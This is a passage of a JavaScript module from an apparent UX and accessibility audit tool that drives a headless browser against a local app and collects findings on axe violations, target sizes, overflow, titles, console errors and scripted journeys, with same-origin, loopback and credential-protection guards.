 * ```
 *
 * So `success: false` at exit 0 is a real failure mode, and a caller that only
 * checked `code !== 0` would record "0 findings" for a check that never ran.
 * Every failure shape collapses into `{ok: false}` here and the caller turns
 * that into a `measure-failed` skip.
 *
 * @param {{stdout?: string, code?: number}} result - as returned by `exec`
 * @returns {{ok: true, value: unknown}|{ok: false}}
 */
export function readCommandPayload(result) {
  if (!result || result.code !== 0) return { ok: false };
  const parsed = parseEvalOutput(result.stdout);
  if (!parsed.ok) return { ok: false };
  const value = parsed.value;
  if (value && typeof value === 'object' && !Array.isArray(value) && 'success' in value) {
    if (value.success !== true) return { ok: false };
    return { ok: true, value: value.data ?? null };
  }
  return { ok: true, value };
}

/**
 * Read the completion value of an `agent-browser eval … --json` result: the
 * same envelope as {@link readCommandPayload}, plus the `data.result` hop the
 * eval command adds.
 *
 * @param {{stdout?: string, code?: number}} result
 * @returns {{ok: true, value: unknown}|{ok: false}}
 */
export function readEvalPayload(result) {
  const payload = readCommandPayload(result);
  if (!payload.ok) return { ok: false };
  const value = payload.value;
  if (value && typeof value === 'object' && !Array.isArray(value) && 'result' in value) {
    return { ok: true, value: value.result };
  }
  return { ok: true, value };
}

/** Flatten an axe `target` (nested arrays preserve shadow-DOM boundaries) into one selector string. */
function flattenTarget(target) {
  if (Array.isArray(target)) return target.map((part) => flattenTarget(part)).filter(Boolean).join(' >>> ');
  return String(target ?? '').trim();
}

/**
 * One finding per axe violation × node target (PRD § 3 AC: two axe rules on one
 * selector stay two findings, which holds because the rule id is in the checkId
 * and therefore in the fingerprint).
 *
 * @param {object|Array} axeJson - parsed `a11y --json` payload, or its `violations` array
 * @param {{route: string, viewport: string, build: string, evidence?: object}} ctx
 * @returns {object[]} findings
 */
export function findingsFromAxe(axeJson, { route, viewport, build, evidence } = {}) {
  const payload = axeJson && typeof axeJson === 'object' ? axeJson : {};
  const violations = Array.isArray(payload) ? payload : (payload.violations ?? []);
  const findings = [];
  for (const violation of Array.isArray(violations) ? violations : []) {
    const ruleId = String(violation?.id ?? '').trim();
    if (ruleId.length === 0) continue;
    const severity = severityForAxeImpact(violation?.impact);
    const nodes = Array.isArray(violation?.nodes) && violation.nodes.length > 0 ? violation.nodes : [{ target: [':root'] }];
    for (const node of nodes) {
      const selector = flattenTarget(node?.target) || ':root';
      findings.push(
        makeFinding({
          checkId: `axe-${ruleId}`,
          locator: viewportLocator(route, viewport, selector),
          severity,
          build,
          message: String(violation?.help ?? `axe rule ${ruleId} violated`),
          evidence: { ...(evidence ?? {}), impact: violation?.impact ?? null, helpUrl: violation?.helpUrl ?? null },
        }),
      );
    }
  }
  return findings;
}

function targetBoxes(payload) {
  const boxes = Array.isArray(payload) ? payload : payload?.targets;
  return Array.isArray(boxes) ? boxes : null;
}

/** Older measurements have no exemption flags and contribute zero. */
function countTargetExemptions(counts, boxes) {
  for (const box of boxes) {
    if (box?.exempt === undefined) continue;
    for (const key of ['inline', 'hit_area']) {
      const flag = box.exempt?.[key];
      if (flag === true) counts[key]++;
      else if (flag !== false) counts.partial = true;
    }
  }
}

/**
 * Target-size findings from the `measures.mjs` TARGET_SIZE_EVAL payload.
 *
 * The eval answers a plain OBJECT `{targets, scanned, truncated}` (measured
 * against the real browser 2026-09-12). Each undersized box can carry exemption
 * flags. A bare ARRAY is accepted too, so a caller that already
 * projected `.targets` keeps working. `truncated: true` means the scan hit its
 * cap, which is stamped onto every finding of that page: a truncated scan is a
 * population statement, and a finding derived from one must say so.
 *
 * @param {{targets: Array, scanned?: number, truncated?: boolean}|Array<{selector: string, width: number, height: number}>} targets
 * @param {{route: string, viewport: string, build: string, evidence?: object,
 *   classify?: (box: {width: number, height: number}) => ('floor'|'target'|null)}} ctx
 *   `classify` defaults to `measures.mjs` `classifyTargetSize` once `collect()`
 *   has loaded it — the thresholds live there and are NOT duplicated here.
 * @returns {object[]} findings
 * @throws {CollectError} code `measures-unavailable` when no classifier is reachable
 */
export function findingsFromTargets(targets, { route, viewport, build, evidence, classify } = {}) {
  const classifier = classify ?? classifyTargetSizeRef;
  if (typeof classifier !== 'function') {
    throw new CollectError(
      'measures-unavailable',
      'findingsFromTargets: pass `classify` (measures.mjs classifyTargetSize) — thresholds are not duplicated here',
    );
  }
  const bareBoxes = Array.isArray(targets);
  const list = targetBoxes(targets) ?? [];
  const truncated = !bareBoxes && targets?.truncated === true;
  const findings = [];
  for (const box of list) {
    if (box?.exempt?.inline === true) continue;
    const hitArea = box?.exempt?.hit_area === true;
    if (hitArea && box.verdict !== 'target') continue;
    const width = Number(box?.width);
    const height = Number(box?.height);
    if (!Number.isFinite(width) || !Number.isFinite(height)) continue;
    // The eval classifies raw dimensions and rounds only the reported size.
    const band = (hitArea || !bareBoxes) && box.verdict !== undefined ? box.verdict : classifier({ width, height });
    if (band !== 'floor' && band !== 'target') continue;
    const checkId = band === 'floor' ? CHECK_IDS.TARGET_SIZE_FLOOR : CHECK_IDS.TARGET_SIZE_TARGET;
    findings.push(
      makeFinding({
        checkId,
        locator: viewportLocator(route, viewport, box?.selector ?? ''),
        severity: SEVERITY_BY_CHECK[checkId],
        build,
        message: `interactive target measures ${width}×${height} CSS px`,
        evidence: { ...(evidence ?? {}), width, height, ...(truncated ? { truncated: true } : {}) },
      }),
    );
  }
  return findings;
}

/**
 * Horizontal-overflow finding, or `null` when the page fits. Locator selector
 * is the literal `document` — the overflow is a property of the page, not of an
 * element.
 *
 * The verdict is `measures.mjs` `hasHorizontalOverflow()`, which applies the
 * `OVERFLOW_TOLERANCE_PX` (1 px) tolerance only to a fractional excess proven
 * by `contentRight` (#2353). One predicate, in the module that owns it; this
 * function passes it every field it decides on.
 *
 * `contentRight` is passed through only when it is a finite number — never
 * `Number()`-coerced, since `Number(null)` is `0` and would turn an absent
 * measurement into a measured extent.
 *
 * @param {{scrollWidth: number, innerWidth: number, viewportWidth?: number, contentRight?: number|null}} overflow - OVERFLOW_EVAL payload
 * @param {{route: string, viewport: string, build: string, evidence?: object}} ctx
 * @returns {object|null}
 */
export function findingFromOverflow(overflow, { route, viewport, build, evidence } = {}) {
  const scrollWidth = Number(overflow?.scrollWidth);
  const innerWidth = Number(overflow?.innerWidth);
  const viewportWidth = Number.isFinite(overflow?.viewportWidth) ? overflow.viewportWidth : innerWidth;
  const contentRight = Number.isFinite(overflow?.contentRight) ? overflow.contentRight : null;
  if (!hasHorizontalOverflow({ scrollWidth, viewportWidth, contentRight })) return null;
  return makeFinding({
    checkId: CHECK_IDS.HORIZONTAL_OVERFLOW,
    locator: viewportLocator(route, viewport, 'document'),
    severity: SEVERITY_BY_CHECK[CHECK_IDS.HORIZONTAL_OVERFLOW],
    build,
    message: `page scrolls horizontally: scrollWidth ${scrollWidth} > viewport width ${viewportWidth}`,
    evidence: { ...(evidence ?? {}), scrollWidth, innerWidth, viewportWidth, ...(contentRight === null ? {} : { contentRight }) },
  });
}

/**
 * Title-mismatch finding, or `null` when the title matches `title-pattern`
 * (or when the route declares no pattern — an absent expectation is not a defect).
 *
 * @param {string} title - measured `document.title`
 * @param {string|undefined} pattern - route `title-pattern` (a regular expression)
 * @param {{route: string, viewport: string, build: string, evidence?: object}} ctx
 * @returns {object|null}
 * @throws {CollectError} code `invalid-title-pattern` — a manifest defect. It can
 *   only be reached by a caller that skipped {@link assertTitlePatternsCompile};
 *   `collect()` validates every route pattern BEFORE it opens a browser, so a
 *   broken manifest never starts a run half-way.
 */
export function findingFromTitle(title, pattern, { route, viewport, build, evidence } = {}) {
  const verdict = titleMatches(String(title ?? ''), pattern);
  if (!verdict.ok) {
    throw new CollectError('invalid-title-pattern', `route ${route}: title-pattern is not a valid regular expression`);
  }
  if (verdict.matched) return null;
  const measured = String(title ?? '');
  return makeFinding({
    checkId: CHECK_IDS.TITLE_MISMATCH,
    locator: viewportLocator(route, viewport, 'title'),
    severity: SEVERITY_BY_CHECK[CHECK_IDS.TITLE_MISMATCH],
    build,
    message: `page title does not match title-pattern ${String(pattern)}`,
    evidence: { ...(evidence ?? {}), title: measured },
  });
}

/** Normalise the `errors --json` payload (array, `{errors: []}`, or `{count: n}`) into an array. */
function normalizeErrors(payload) {
  if (Array.isArray(payload)) return payload;
  if (payload && typeof payload === 'object') {
    if (Array.isArray(payload.errors)) return payload.errors;
    if (Array.isArray(payload.messages)) return payload.messages;
    if (Number.isFinite(Number(payload.count))) return new Array(Number(payload.count)).fill({});
  }
  return [];
}

/**
 * ONE `console-errors` finding per route × viewport when at least one page error
 * was recorded (PRD § 2 S3: the check is "≥ 1 Fehler auf der Route", not one
 * finding per error — otherwise a single broken script inflates the ledger).
 *
 * @param {*} errors - parsed `errors --json` payload
 * @param {{route: string, viewport: string, build: string, evidence?: object}} ctx
 * @returns {object[]} zero or one finding
 */
export function findingsFromErrors(errors, { route, viewport, build, evidence } = {}) {
  const list = normalizeErrors(errors);
  if (list.length === 0) return [];
  return [
    makeFinding({
      checkId: CHECK_IDS.CONSOLE_ERRORS,
      locator: viewportLocator(route, viewport, 'console'),
      severity: SEVERITY_BY_CHECK[CHECK_IDS.CONSOLE_ERRORS],
      build,
      message: `${list.length} page error(s) recorded on this route`,
      evidence: { ...(evidence ?? {}), errorCount: list.length },
    }),
  ];
}

/**
 * Journey findings (PRD § 3 AC): `journey-failed` when `success` was never
 * reached, with a diagnostic when a step reply was ambiguous. A successful
 * journey exceeding `max-steps` produces `journey-step-count`.
 *
 * @param {{name: string, viewport: string, stepsRun: number, maxSteps: number,
 *   success: boolean, stepFailed?: boolean, build: string, evidence?: object}} ctx
 * @returns {object[]}
 */
export function journeyFindings({ name, viewport, stepsRun, maxSteps, success, stepFailed, build, evidence } = {}) {
  const locator = journeyLocator(viewport, name);
  const steps = Number(stepsRun) || 0;
  const budget = Number(maxSteps);
  if (!success) {
    const diagnostic = stepFailed ? ' (ambiguous agent-browser step reply)' : '';
    return [
      makeFinding({
        checkId: CHECK_IDS.JOURNEY_FAILED,
        locator,
        severity: SEVERITY_BY_CHECK[CHECK_IDS.JOURNEY_FAILED],
        build,
        message: `journey did not reach its success condition after ${steps} step(s)${diagnostic}`,
        evidence: { ...(evidence ?? {}), stepsRun: steps, maxSteps: budget },
      }),
    ];
  }
  if (Number.isFinite(budget) && steps > budget) {
    return [
      makeFinding({
        checkId: CHECK_IDS.JOURNEY_STEP_COUNT,
        locator,
        severity: SEVERITY_BY_CHECK[CHECK_IDS.JOURNEY_STEP_COUNT],
        build,
        message: `journey reached success in ${steps} step(s), budget is ${budget}`,
        evidence: { ...(evidence ?? {}), stepsRun: steps, maxSteps: budget },
      }),
    ];
  }
  return [];
}

/** Lazily load `measures.mjs` (sibling module, written in the same wave) and cache its classifier. */
async function loadMeasures(injected) {
  if (injected) {
    measuresModule = injected;
    classifyTargetSizeRef = injected.classifyTargetSize ?? classifyTargetSizeRef;
    return injected;
  }
  if (measuresModule) return measuresModule;
  measuresModule = await import('./measures.mjs');
  classifyTargetSizeRef = measuresModule.classifyTargetSize ?? null;
  return measuresModule;
}

/**
 * Re-assert the loopback guards at the Stufe-1 entry point.
 *
 * `manifest.mjs` guards these at parse time; collect.mjs asserts them again
 * because the AC names THIS module as the thing that must refuse to drive a
 * browser against production, and a guard that depends on its caller having run
 * another guard is not a guard (BV-002). No env VALUE is ever put in the message.
 *
 * Defence in depth means running the guard twice — never OWNING a second
 * predicate: the two copies had already drifted (this one accepted `0.0.0.0`
 * and `*.localhost`, `manifest.mjs` did not), so the predicates below are
 * `manifest.mjs`'s, re-thrown as {@link CollectError} for this module's callers.
 *
 * @param {object} frontmatter
 * @param {Map<string,string>} envMap
 */
function assertLoopback(frontmatter, envMap) {
  try {
    assertLoopbackBaseUrl(frontmatter);
    assertGuardedEnvsLoopback(frontmatter, envMap);
  } catch (error) {
    if (error?.name === 'ManifestError') throw new CollectError(error.code, error.message);
    throw error;
  }
}

/**
 * Resolve a manifest-supplied location against `base-url` and REQUIRE the same
 * origin.
 *
 * "Is it loopback?" is not enough: `http://127.0.0.1:9999` is loopback and is
 * still a different application — and an absolute `start:` on an attacker host
 * plus a `fill #pw ${LOGIN_PASSWORD}` step would type the live credential into
 * that page. Origin equality is the only predicate that keeps the run inside
 * the app the manifest declares.
 *
 * The message never carries the resolved URL: it may hold a query string or
 * embedded credentials, and this module's contract is that nothing secret
 * reaches a message, a log line or an artefact.
 *
 * @param {string} baseUrl - already normalised (no trailing slash)
 * @param {unknown} value - a route `path` or a journey `start`
 * @param {{code: string, subject: string}} ctx - `subject` names the manifest
 *   entry (route path or `journey <name>`), never the URL
 * @returns {string} the absolute, same-origin URL to open
 * @throws {CollectError} with `ctx.code`
 */
function resolveWithinOrigin(baseUrl, value, { code, subject }) {
  const base = new URL(baseUrl);
  let resolved;
  try {
    resolved = new URL(String(value ?? ''), base);
  } catch {
    throw new CollectError(code, `${subject} is not a resolvable location`);
  }
  if (resolved.origin !== base.origin) {
    throw new CollectError(code, `${subject} resolves outside the base-url origin — refusing to drive a foreign app`);
  }
  return resolved.toString();
}

/**
 * Re-throw a step-validation CollectError with WHERE it failed (journey name,
 * login or wait list, step number) — the messages themselves only say "step"
 * (#2331). Code unchanged; token and value stay out of the message.
 */
function withStepContext(where, check) {
  try {
    return check();
  } catch (err) {
    if (err instanceof CollectError) throw new CollectError(err.code, `${err.message} (${where})`);
    throw err;
  }
}

/**
 * Parse a scheme-led `open` token WITHOUT a base and return its normalised href;
 * refuse it when it leaves `baseUrl`'s origin. The URL is never named.
 */
function absoluteSameOrigin(baseUrl, value) {
  let url;
  try {
    url = new URL(value);
  } catch {
    throw new CollectError('step-open-off-origin', 'step `open` is not a resolvable location');
  }
  if (url.origin !== new URL(baseUrl).origin) {
    throw new CollectError('step-open-off-origin', 'step `open` resolves outside the base-url origin — refusing to drive a foreign app');
  }
  return url.href;
}

/**
 * Refuse every `wait --fn <js>` step in a run that carries credentials (#2332).
 *
 * A run is credentialed when the manifest has a `login-command` (its steps
 * type a persona's values even without a placeholder in view) or any login or
 * journey step holds a `${LOGIN_*}` placeholder. There, a page script could
 * read a field after the `fill` and send it away, or schedule a navigation
 * that fires between the origin read and the credential batch — so no step
 * may run one. Census 2026-11-29 (`agent-browser --help` 0.43.0, `get`/`find`/
 * `is`/`keyboard` subcommands): `wait --fn` is the only caller-supplied page
 * script among {@link STEP_VERBS}; `eval` is not listed, and `open javascript:`
 * has origin `null` and is refused by the `open` origin check.
 *
 * Reads the RAW split tokens: the checked `open` URL percent-encodes `{}`,
 * so `open /invite/${LOGIN_EMAIL}` would no longer show its placeholder.
 * Runs after every other step check, so earlier refusals keep their code.
 * The message names the location only, never the script.
 *
 * @param {Array<{where: string, raw: string[]}>} steps - validated steps as split, before normalisation
 * @param {{hasLogin: boolean}} opts
 * @throws {CollectError} `step-fn-with-credentials`
 */
function assertNoPageScriptWithCredentials(steps, { hasLogin }) {
  const credentialed = hasLogin || steps.some(({ raw }) => raw.some((token) => CREDENTIAL_PLACEHOLDER.test(token)));
  if (!credentialed) return;
  for (const { where, raw } of steps) {
    if (raw[0] === 'wait' && raw.includes('--fn')) {
      throw new CollectError(
        'step-fn-with-credentials',
        `\`wait --fn\` runs page script and is refused in a run with credentials — use wait --url, --load, --text or <selector> --state hidden (${where})`,
      );
    }
  }
}

function assertPrimary(primary, where) {
  if (primary !== undefined && (!Array.isArray(primary) ||
      !primary.every(item => typeof item === 'string' && item.trim()))) {
    throw new CollectError('invalid-primary', `${where} needs a list of non-empty CSS selectors for primary`);
  }
}

function assertJourneyMeasures(journey, name, steps, locations) {
  if (journey?.measure === undefined) return;
  const invalid = (message) => {
    throw new CollectError('invalid-journey-measure', `journey ${name} measure: ${message}`);
  };
  if (!Array.isArray(journey.measure)) invalid('expected a list');
  const states = new Set();
  const indices = new Set();
  for (const item of journey.measure) {
    if (!item || typeof item !== 'object' || Array.isArray(item)) invalid('expected an object');
    const index = item['after-step'];
    if (!Number.isInteger(index) || index < 1 || index > steps.length || indices.has(index)) {
      invalid('after-step must be a unique one-based step index');
    }
    if (typeof item.state !== 'string' || !item.state.trim() || states.has(item.state)) {
      invalid('state must be a unique non-empty name');
    }
    const pattern = item['title-pattern'];
    if (pattern !== undefined && (typeof pattern !== 'string' || !titleMatches('', pattern).ok)) {
      invalid('title-pattern must be a valid regular expression');
    }
    assertPrimary(item.primary, `journey ${name} state ${displayName(item.state)}`);
    const location = stateLocation(journey, item);
    // `|` separates locator parts, `/` the journey from its state.
    if (location.includes('|') || item.state.includes('/') || locations.has(location)) {
      invalid('journey and state names must form a unique location, without "|" and without "/" in the state');
    }
    locations.add(location);
    states.add(item.state);
    indices.add(index);
  }
}

function stateLocation(journey, item) {
  return `state:${journey.name ?? 'journey'}/${item.state}`;
}

function skipStates(skipped, journey, viewport, pending, cause) {
  for (const item of pending) {
    const name = stateLocation(journey, item);
    const scope = { kind: 'route', name, viewport };
    skipped.push(skipEntry(`${displayName(name)}|${displayName(viewport)}|state`,
      cause?.reason ?? SKIP_REASONS.MEASURE_FAILED, scope, {
        ...cause, message: cause?.message ?? 'The journey did not reach a verifiable state.',
      }));
  }
}

function primaryFinding({ selector, ratio, cut, covered }, { route, viewport, build, evidence }) {
  if (!covered && !Object.values(cut).some(px => px > 1)) return null;
  const missing = Object.entries(cut).map(([side, px]) => `${side} ${Math.round(px * 10) / 10}px`).join(', ');
  return makeFinding({
    checkId: CHECK_IDS.PRIMARY_ACTION_CUT_OFF,
    severity: SEVERITY_BY_CHECK[CHECK_IDS.PRIMARY_ACTION_CUT_OFF],
    locator: viewportLocator(route, viewport, selector),
    build,
    message: covered ? 'Primary action covered by another element' : `Primary action cut off (${missing})`,
    evidence: { ...evidence, selector, ratio, cut, covered },
  });
}

/** Parse a `WxH` viewport string into `[width, height]`, or `null` when malformed. */
function parseViewport(value) {
  const match = /^\s*(\d+)\s*[xX×]\s*(\d+)\s*$/.exec(String(value ?? ''));
  return match ? [Number(match[1]), Number(match[2])] : null;
}

/** Keep the display text alongside the recorded measurement scope. */
function skipEntry(what, reason, scope, { message, width, expectedWidth } = {}) {
  const entry = { what, reason, scope };
  if (message !== undefined) entry.message = message;
  if (Number.isFinite(width)) entry.width = width;
  if (Number.isFinite(expectedWidth)) entry.expectedWidth = expectedWidth;
  return entry;
}

/** One report row per label. The ledger still records each affected scope. */
function summarizeSkips(skipped) {
  const byWhat = new Map();
  for (const { what, reason } of skipped) {
    if (!byWhat.has(what)) byWhat.set(what, { what, reasons: [], count: 0 });
    const row = byWhat.get(what);
    row.count += 1;
    if (!row.reasons.includes(reason)) row.reasons.push(reason);
  }
  return [...byWhat.values()];
}

/** `redirectedRoutes`: route path → `{viewport, to}[]`, each `to` already redacted. */
function noMeasurementsMessage(skipped, redirectedRoutes) {
  const counts = new Map();
  for (const { reason } of skipped) counts.set(reason, (counts.get(reason) ?? 0) + 1);
  const redirected = [...redirectedRoutes.values()].flat();
  if (redirected.length) counts.set('redirected', redirected.length);
  const reasons = [...counts].map(([reason, count]) => `${count} × ${reason}`).join(', ');
  const targets = [...new Set(redirected.map(({ to }) => to))];
  const more = targets.length > 3 ? ` and ${targets.length - 3} more` : '';
  const redirects = targets.length ? ` Redirected to: ${targets.slice(0, 3).join(', ')}${more}.` : '';
  return `No routes or journeys were measured (${reasons || 'no route or journey viewport pairs'}).${redirects}`;
}

/**
 * Run Stufe 1 end to end.
 *
 * @param {object} opts
 * @param {string} opts.repoRoot - absolute repo root of the TARGET repo
 * @param {{frontmatter: object, manifestHash: string}} opts.manifest - as returned by `manifest.mjs` `loadManifest()`
 * @param {Map<string,string>} [opts.envMap] - resolved env-file map from `loadManifest()`
 *   (VALUES; never written anywhere). MUST be a `Map` — the same type `manifest.mjs` uses.
 * @param {string} opts.rubricHash - hash of `skills/ux-grill/rubric-v2.md`
 * @param {typeof defaultExec} [opts.exec]
 * @param {string} [opts.runId]
 * @param {() => Date} [opts.now] - clock seam for the run-record timestamp
 * @param {object} [opts.measures] - injected `measures.mjs` namespace (tests); defaults to the real module
 * @param {(persona: object, envMap: Map<string,string>) => {email: string, password: string}} [opts.resolveCredentials]
 *   defaults to `manifest.mjs` `resolvePersonaCredentials`, loaded lazily
 * @returns {Promise<{runId: string, runDir: string, findings: object[], runRecord: object,
 *   skipped: object[], skipSummary: Array<{what: string, reasons: string[], count: number}>,
 *   exitCode: number, message: string|null}>}
 * @throws {CollectError} on a precondition failure, or when the first login or
 *   route open fails, or the preparatory open fails before the app ever loaded
 *   or in a run with a `login-command` (`base-url-unreachable`)
 */
export async function collect({
  repoRoot,
  manifest,
  envMap = new Map(),
  rubricHash,
  exec = defaultExec,
  runId = makeRunId(),
  now = () => new Date(),
  measures = null,
  resolveCredentials: customResolver = null,
} = {}) {
  if (typeof repoRoot !== 'string' || repoRoot.length === 0) {
    throw new CollectError('invalid-args', 'collect: repoRoot must be a non-empty string');
  }
  if (typeof rubricHash !== 'string' || rubricHash.length === 0) {
    throw new CollectError('invalid-args', 'collect: rubricHash must be a non-empty string');
  }
  const frontmatter = manifest?.frontmatter;
  const manifestHash = manifest?.manifestHash;
  if (!frontmatter || typeof frontmatter !== 'object' || typeof manifestHash !== 'string' || manifestHash.length === 0) {
    throw new CollectError('invalid-manifest', 'collect: manifest must carry {frontmatter, manifestHash} from loadManifest()');
  }
  const build = frontmatter.build;
  if (build !== 'dev' && build !== 'prod') {
    throw new CollectError('invalid-manifest', `collect: manifest build must be 'dev' or 'prod', got ${String(build)}`);
  }
  if (!(envMap instanceof Map)) {
    throw new TypeError('collect: envMap must be a Map (loadManifest() returns one)');
  }
  assertLoopback(frontmatter, envMap);

  const measuresNs = await loadMeasures(measures);
  const baseUrl = String(frontmatter['base-url']).replace(/\/+$/, '');
  const viewports = Array.isArray(frontmatter.viewports) ? frontmatter.viewports : [];
  const routes = Array.isArray(frontmatter.routes) ? frontmatter.routes : [];
  const journeys = Array.isArray(frontmatter.journeys) ? frontmatter.journeys : [];
  const personas = Array.isArray(frontmatter.personas) ? frontmatter.personas : [];

  // BV-004: one login persona per run; revisit when a manifest needs a second
  // route persona. Journeys can still name their own credential substitutions.
  let login = null;
  /** Every validated login, wait and journey step: location and raw split tokens (#2332). */
  const checkedSteps = [];
  if (frontmatter['login-command'] !== undefined) {
    const command = frontmatter['login-command'];
    if (!command || typeof command !== 'object' || Array.isArray(command)
      || typeof command.persona !== 'string' || command.persona.trim().length === 0
      || !Array.isArray(command.steps) || !command.steps.every((line) => typeof line === 'string')
      || (command.success !== undefined && typeof command.success !== 'string')) {
      throw new CollectError('invalid-login-command', 'login-command needs a persona, string steps and an optional success regex');
    }
    const persona = personas.find((entry) => entry?.name === command.persona);
    if (!persona) throw new CollectError('invalid-login-command', 'login-command persona must name a declared persona');
    let successRe = null;
    if (command.success !== undefined) {
      try {
        successRe = new RegExp(command.success);
      } catch {
        throw new CollectError('invalid-login-command', 'login-command success must be a valid regex');
      }
    }
    command.steps.forEach((line, index) => {
      const where = `login-command step ${index + 1}`;
      const raw = withStepContext(where, () => splitStepLine(line));
      withStepContext(where, () => assertStepArgv(raw, { baseUrl }));
      checkedSteps.push({ where, raw });
    });
    login = { persona, steps: command.steps, successRe };
  }
  const waits = frontmatter.wait === undefined ? [] : frontmatter.wait;
  if (!Array.isArray(waits) || !waits.every((line) => typeof line === 'string')) {
    throw new CollectError('invalid-wait', 'wait must be a list of wait commands');
  }
  waits.forEach((line, index) => {
    const where = `wait step ${index + 1}`;
    withStepContext(where, () => assertWaitStep(line, baseUrl));
    checkedSteps.push({ where, raw: splitStepLine(line) });
  });

  // Every manifest DEFECT is decided here, before a browser exists: a run that
  // dies half-way has already written artefacts and appended nothing to the
  // ledger, which is the worst of both outcomes.
  const routeUrls = new Map();
  for (const viewport of viewports) {
    const name = String(viewport?.name ?? '');
    if (name.trim().length === 0) {
      throw new CollectError('invalid-viewport', 'every viewports[] entry needs a non-empty name');
    }
  }
  for (const route of routes) {
    const routePath = String(route?.path ?? '/');
    routeUrls.set(route, resolveWithinOrigin(baseUrl, routePath, {
      code: 'route-path-off-origin',
      subject: `route ${displayName(routePath)}`,
    }));
    assertPrimary(route?.primary, `route ${displayName(routePath)}`);
    const verdict = titleMatches('', route?.['title-pattern']);
    if (!verdict.ok) {
      throw new CollectError('invalid-title-pattern', `route ${displayName(routePath)}: title-pattern is not a valid regular expression`);
    }
  }
  const journeyUrls = new Map();
  const stateLocations = new Set();
  for (const journey of journeys) {
    const name = displayName(journey?.name ?? 'journey');
    journeyUrls.set(journey, resolveWithinOrigin(baseUrl, journey?.start ?? '/', {
      code: 'journey-start-off-origin',
      subject: `journey ${name}`,
    }));
    const steps = Array.isArray(journey?.steps) ? journey.steps : [];
    assertJourneyMeasures(journey, name, steps, stateLocations);
    steps.forEach((line, index) => {
      const where = `journey ${name} step ${index + 1}`;
      const raw = withStepContext(where, () => splitStepLine(line));
      if (journey.measure !== undefined && raw.some(token => CREDENTIAL_PLACEHOLDER.test(token))) {
        throw new CollectError('measure-with-credentials', `${where}: measurements may save typed values in HTML. Use login-command.`);
      }
      withStepContext(where, () => assertStepArgv(raw, { baseUrl }));
      checkedSteps.push({ where, raw });
    });
  }
  assertNoPageScriptWithCredentials(checkedSteps, { hasLogin: login !== null });

  // After the manifest checks, before any artefact or session exists.
  await assertAgentBrowserVersion({ exec });

  const runDir = runDirPath(repoRoot, runId);
  const shotsDir = screenshotsDir(repoRoot, runId);
  const aDir = axeDir(repoRoot, runId);
  const mDir = measuresDir(repoRoot, runId);
  for (const dir of [runDir, shotsDir, aDir, mDir]) fs.mkdirSync(dir, { recursive: true });

  const session = await resolveSession(exec, repoRoot, runId);
  const findings = [];
  const skipped = [];
  const journeyResults = [];
  const ranViewports = [];
  const ranRoutes = new Set();
  const measuredRoutes = new Set();
  const redirectedRoutes = new Map();
  const redirectSecrets = personaSecretPatterns(null, personas, envMap);
  // A custom resolver can supply values that are absent from envMap.
  const resolveCredentials = customResolver && ((persona, values) => {
    const credentials = customResolver(persona, values);
    redirectSecrets.push(...personaSecretPatterns(credentials, [], values));
    return credentials;
  });
  const viewportModes = [];
  const targetSizeExempt = { inline: 0, hit_area: 0, partial: false };
  let isFirstOpen = true;
  let hasAppDocument = false;
  let appOpened = false; // the app loaded at least once in this run
  let openAttempted = false; // any `open` was issued, successful or not
  let measured = false;

  const run = async (args, opts) => {
    if (args[0] === 'open') openAttempted = true;
    const result = await exec([...args, '--session', session], opts);
    if (args[0] === 'open' && commandSucceeded(result)) {
      hasAppDocument = args[1] !== 'about:blank';
      appOpened ||= hasAppDocument;
    }
    return result;
  };
  // Hash-only navigation reuses the previous document. Reset only at measurement
  // boundaries, never inside login or a scripted journey. A failed reset is a
  // skip even when device preparation preceded the first real route.
  const openMeasurement = async (url) => {
    // `includes`, not `URL.hash`: an empty fragment reads as '' but still does not reload.
    // A failed open may have loaded its document all the same.
    if (openAttempted && url.includes('#')) {
      const blank = await run(['open', 'about:blank']).catch(() => null);
      if (!commandSucceeded(blank)) return null;
    }
    return run(['open', url]);
  };
  const relative = (absolute) => path.relative(runDir, absolute);
  const measurePage = async (routePath, viewport, { 'title-pattern': titlePattern, primary, url } = {}, isRoute = false) => {
    const vpName = String(viewport.name ?? 'viewport');
    const scope = { kind: 'route', name: routePath, viewport: vpName };
    let usableValue = false;
    /** A measurement that did not happen is a SKIP, never a silent zero. */
    const measureFailed = (call, message) => {
      const what = `${displayName(routePath)}|${displayName(vpName)}|${call}`;
      skipped.push(skipEntry(what, SKIP_REASONS.MEASURE_FAILED, scope, { message }));
    };
    const measuredValue = (call, payload) => {
      const value = payload.ok ? (payload.value ?? null) : null;
      if (value === null) measureFailed(call);
      else usableValue = true;
      return value;
    };
    // #2429: a protected route that lands on /login measured the login page.
    // BV-004 ceiling: an unreadable address counts as not redirected. Revisit
    // when a run reports a redirected route as measured.
    const noteRedirect = async () => {
      const finalUrl = isRoute ? await readPageUrl(run) : null;
      const target = finalUrl === null ? null : redirectTarget(finalUrl, url);
      if (target === null) return false;
      const to = redactSpans(target, redirectSecrets);
      redirectedRoutes.set(routePath, [...(redirectedRoutes.get(routePath) ?? []), { viewport: vpName, to }]);
      return true;
    };
    if (!await runWaits(run, waits, baseUrl)) {
      measureFailed('wait', isRoute ? undefined : 'The state readiness wait failed.');
      // The redirect is often why the awaited element never came.
      await noteRedirect();
      return;
    }
    if (!isRoute && waits.length && await pageOnBaseOrigin(run, baseUrl) !== null) {
      measureFailed('origin', 'Could not verify the page origin after waiting.');
      return;
    }
    if (isRoute) ranRoutes.add(routePath);
    const stem = artefactStem({ route: routePath, viewport: vpName });

    // Command measurements can also return a nested result, including null.
    const titleValue = measuredValue('get:title', readEvalPayload(await run(['get', 'title', '--json'])));
    const title = titleValue === null ? '' : readTitle(titleValue);

    const redirected = await noteRedirect();

    const axePath = path.join(aDir, `${stem}.json`);
    const settle = readEvalPayload(await run(['eval', AXE_SETTLED_EVAL, '--json']));
    const colorsUnsettled = settle.ok && settle.value === AXE_UNSETTLED;
    let actions;
    if (primary?.length) {
      const selectors = [...new Set(primary)];
      const result = await evalJson(run, primaryActionEval(selectors));
      const rows = result.ok && Array.isArray(result.value) ? result.value : [];
      actions = [];
      for (const [index, selector] of selectors.entries()) {
        const action = rows[index];
        if (action?.selector === selector) actions.push(action);
        const usable = action?.selector === selector && action.found && action.cut;
        if (usable) usableValue = true;
        if (!usable || action.covered === null) {
          measureFailed(PRIMARY_ACTION_SKIP_CALL, `Could not measure ${usable ? 'whether something covers ' : ''}${displayName(selector)}.`);
        }
      }
    }
    let axe = null;
    if (settle.ok) {
      const axeResult = await run(['a11y', '--tags', 'wcag2a,wcag2aa', '--json']);
      fs.writeFileSync(axePath, axeResult.stdout, 'utf8');
      axe = measuredValue('a11y', readEvalPayload(axeResult));
